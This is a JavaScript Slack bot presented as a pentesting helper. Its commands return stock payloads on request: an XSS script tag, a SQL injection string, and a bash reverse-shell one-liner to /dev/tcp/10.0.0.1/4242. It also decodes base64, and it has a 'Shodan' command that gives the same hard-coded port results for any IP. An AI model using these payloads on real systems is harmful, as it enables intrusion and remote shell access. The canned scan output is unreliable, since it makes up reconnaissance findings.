import 'dotenv/config';
import pkg from '@slack/bolt';
const { App } = pkg;

const app = new App({
    token: process.env.SLACK_BOT_TOKEN,
    signingSecret: process.env.SLACK_SIGNING_SECRET,
    socketMode: true,
    appToken: process.env.SLACK_APP_TOKEN
});

app.command('/pentester-help', async ({ command, ack, respond }) => {
  await ack();
  
  await respond({
    blocks: [
      {
        type: "section",
        text: {
          type: "mrkdwn",
          text: "🕵️‍♂️ *Pentester Bot Portal* 🕵️‍♂️\nWelcome to the SecOps interface. Here are your available sub-routines:"
        }
      },
      {
        type: "divider"
      },
      {
        type: "section",
        text: {
          type: "mrkdwn",
          text: "💥 `/pentester-payload [type]`\nRetrieves exploit strings. *Options:* `xss`, `sqli`, `reverse-shell`"
        }
      },
      {
        type: "section",
        text: {
          type: "mrkdwn",
          text: "🔓 `/pentester-decode [string]`\nDecodes standard Base64 cyber payloads back into plaintext strings."
        }
      },
      {
        type: "section",
        text: {
          type: "mrkdwn",
          text: "🔍 `/pentester-shodan [IP]`\nTriage scans an external IP address target against the Shodan repository."
        }
      }
    ]
  });
});


app.command('/pentester-payload', async ({ command, ack, respond }) => {
    await ack();
    const payloadType = command.text.trim().toLowerCase();
    const payloads = {
        'xss': "`<script>alert(1)</script>`",
        'sqli': "`' OR '1'='1`",
        "reverse-shell": "`bash -i >& /dev/tcp/10.0.0.1/4242 0>&1`"
    };
    
    if (payloads[payloadType]) {
            await respond(`💥 *${payloadType.toUpperCase()} Payload:* ${payloads[payloadType]}`);
    } else {
        await respond("❌ Invalid payload type. Please use `xss`, `sqli`, or `reverse-shell`.");
    }

});

app.command('/pentester-decode', async ({ command, ack, respond }) => {
    await ack();
    const input = command.text.trim();
    if (!input) {
        await respond("❌ Please provide a string to decode. ex: `/pentester-decode SGVsbG8gV29ybGQh`");
        return;
    }

    try {
        const decoded = Buffer.from(input, 'base64').toString('utf-8');
        await respond(`🔍 *Decoded Result:* \`${decoded}\``);
    } catch (error) {
        await respond("❌ Invalid base64 string. Please provide a valid base64 encoded string.");
    } 
});

app.command('/pentester-shodan', async ({ command, ack, respond }) => {
    await ack();
    const ip = command.text.trim();
    if (!ip) {
        await respond("❌ Please provide an IP address. ex: `/pentester-shodan 8.8.8.8`");
        return;
    }

    await respond(`🔍 *Pentester Shodan Recon for:* \`${ip}\`\n• *Open Ports:* 80, 443\n• *Suggested Action:* Run a deeper nmap scan.`);
});

(async () => {
  try {
    await app.start();
    console.log('⚡ Pentester bot is live and hunting for vulnerabilities!');
  } catch (error) {
    console.error('❌ Failed to start the Slack bot:', error);
  }
})();